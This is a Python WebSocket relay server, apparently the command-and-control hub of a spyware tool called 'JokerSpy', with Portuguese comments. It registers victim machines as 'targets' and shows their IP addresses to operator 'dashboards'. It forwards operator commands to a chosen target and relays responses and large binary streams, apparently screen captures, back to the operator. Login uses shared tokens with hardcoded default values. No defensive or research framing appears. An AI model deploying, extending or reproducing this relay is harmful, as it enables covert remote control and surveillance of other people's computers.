import asyncio
import websockets
import json
import logging
import os

# Configuracao de logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ============================================================
# AUTENTICACAO - Altere estes tokens antes de usar em producao
# ============================================================
DASHBOARD_TOKEN = os.environ.get("JOKER_DASH_TOKEN", "joker_dash_2025")
TARGET_TOKEN = os.environ.get("JOKER_TARGET_TOKEN", "joker_target_2025")
# ============================================================

# Grupos de conexoes
targets = {}       # {websocket: {"id": str, "name": str}}
dashboards = {}    # {websocket: {"selected_target": websocket}}
authenticated = set()  # websockets que ja passaram auth

async def broadcast_target_list():
    """Envia a lista atualizada de conexoes para todos os dashboards"""
    if not dashboards:
        return

    target_list = []
    for ws, info in targets.items():
        try:
            ip, port = ws.remote_address
        except Exception:
            ip, port = "?", 0
        target_list.append({
            "id": info["id"],
            "name": info["name"],
            "ip": ip,
            "port": port,
            "address": f"{ip}:{port}"
        })

    message = json.dumps({"type": "list", "targets": target_list})
    if dashboards:
        await asyncio.gather(*[ws.send(message) for ws in list(dashboards)], return_exceptions=True)

async def handler(websocket):
    """Handler principal para conexoes WebSocket"""
    try:
        logger.info(f"Nova conexao de {websocket.remote_address}")

        # === FASE 1: Autenticacao ===
        # Primeira mensagem DEVE ser auth, timeout de 15 segundos
        try:
            raw = await asyncio.wait_for(websocket.recv(), timeout=15)
            data = json.loads(raw)

            if data.get("type") != "auth":
                await websocket.send(json.dumps({"type": "auth_result", "success": False, "error": "Primeira mensagem deve ser auth"}))
                logger.warning(f"Conexao rejeitada (sem auth): {websocket.remote_address}")
                await websocket.close()
                return

            token = data.get("token", "")
            role = data.get("role", "")

            if role == "dashboard" and token == DASHBOARD_TOKEN:
                authenticated.add(websocket)
                await websocket.send(json.dumps({"type": "auth_result", "success": True}))
                logger.info(f"Dashboard autenticado: {websocket.remote_address}")

            elif role == "target" and token == TARGET_TOKEN:
                authenticated.add(websocket)
                await websocket.send(json.dumps({"type": "auth_result", "success": True}))
                logger.info(f"Target autenticado: {websocket.remote_address}")

            else:
                await websocket.send(json.dumps({"type": "auth_result", "success": False, "error": "Token invalido"}))
                logger.warning(f"Auth FALHOU ({role}): {websocket.remote_address} - token incorreto")
                await websocket.close()
                return

        except asyncio.TimeoutError:
            logger.warning(f"Conexao rejeitada (timeout auth): {websocket.remote_address}")
            await websocket.close()
            return

        # === FASE 2: Mensagens (so chega aqui se autenticado) ===
        async for message in websocket:
            try:
                if isinstance(message, str):
                    data = json.loads(message)
                    msg_type = data.get("type")

                    if msg_type == "identify":
                        role = data.get("role")
                        if role == "target":
                            target_id = str(hash(websocket))[-6:]
                            targets[websocket] = {
                                "id": target_id,
                                "name": data.get("name", "Unknown-PC")
                            }
                            logger.info(f"Target '{targets[websocket]['name']}' ({target_id}) conectado.")
                            await broadcast_target_list()

                        elif role == "dashboard":
                            dashboards[websocket] = {"selected_target": None}
                            logger.info(f"Dashboard registrado: {websocket.remote_address}")
                            await broadcast_target_list()

                    elif msg_type == "command" and websocket in dashboards:
                        cmd = data.get("command")
                        target_id_cmd = data.get("target_id")

                        target_ws = next((ws for ws, info in targets.items() if info["id"] == target_id_cmd), None)

                        if cmd == "select":
                            dashboards[websocket]["selected_target"] = target_ws
                            logger.info(f"Dashboard {websocket.remote_address} selecionou {target_id_cmd}")

                        elif cmd == "kill" and target_ws:
                            logger.warning(f"Dashboard solicitou KILL para {target_id_cmd}")
                            await target_ws.close()

                        elif target_ws:
                            logger.info(f"Encaminhando comando '{cmd}' para {target_id_cmd}")
                            try:
                                await target_ws.send(message)
                            except Exception as se:
                                logger.error(f"Falha ao enviar comando ao target: {se}")

                    elif (msg_type == "response" or msg_type == "control_pong") and websocket in targets:
                        for dash_ws, dash_info in list(dashboards.items()):
                            if dash_info.get("selected_target") == websocket:
                                try:
                                    await dash_ws.send(message)
                                except Exception:
                                    pass

                else:
                    # Frames binarios: encaminha so para dashboards que selecionaram este target
                    if websocket in targets:
                        for dash_ws, dash_info in list(dashboards.items()):
                            if dash_info.get("selected_target") == websocket:
                                try:
                                    await dash_ws.send(message)
                                except Exception:
                                    pass

            except Exception as e:
                logger.error(f"Erro ao processar mensagem: {e}")

    except websockets.exceptions.ConnectionClosed as e:
        logger.info(f"Conexao fechada: {websocket.remote_address} ({e})")
    except Exception as e:
        logger.error(f"Erro no handler: {e}")
    finally:
        was_target = websocket in targets
        # limpa selected_target que apontava para este ws
        for dws, dinfo in list(dashboards.items()):
            if dinfo.get("selected_target") is websocket:
                dinfo["selected_target"] = None
        targets.pop(websocket, None)
        dashboards.pop(websocket, None)
        authenticated.discard(websocket)

        if was_target:
            await broadcast_target_list()

async def main():
    logger.info("=" * 50)
    logger.info("JokerSpy Relay Server v3.1 (keepalive estavel)")
    logger.info(f"Dashboard Token: {DASHBOARD_TOKEN[:4]}{'*' * (len(DASHBOARD_TOKEN) - 4)}")
    logger.info(f"Target Token:    {TARGET_TOKEN[:4]}{'*' * (len(TARGET_TOKEN) - 4)}")
    logger.info("Porta: 8765")
    logger.info("=" * 50)

    # ping_interval=20 + ping_timeout=120: evita dropar alvo sob encode pesado
    async with websockets.serve(
        handler,
        "0.0.0.0",
        8765,
        max_size=2 * 1024 * 1024 * 1024,
        ping_interval=20,
        ping_timeout=120,
        close_timeout=5,
        max_queue=64,
    ):
        await asyncio.Future()

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        logger.info("Servidor parado pelo usuario.")
